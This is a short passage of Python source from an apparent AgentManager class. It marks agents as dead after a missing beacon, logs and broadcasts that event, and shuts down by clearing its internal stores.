            self._broadcast({'type': 'agent.dead', 'agent_id': agent.id})
            self._emit('agent.dead', agent_id=agent.id, severity='warning',
                       message=f"Agent {agent.id} marked dead "
                               f"(no beacon for {delta:.0f}s)")
            logger.info("[AgentManager] Agent %s marked dead (no beacon for %.0fs)",
                        agent.id, delta)
            dead.append(agent.id)
        return dead

    async def shutdown(self):
        """Graceful shutdown."""
        logger.info("[AgentManager] Shutting down")
        self._unwire_event_bus()
        with self._lock:
            self.db.clear()
            self._by_external.clear()
            self._ws_clients.clear()
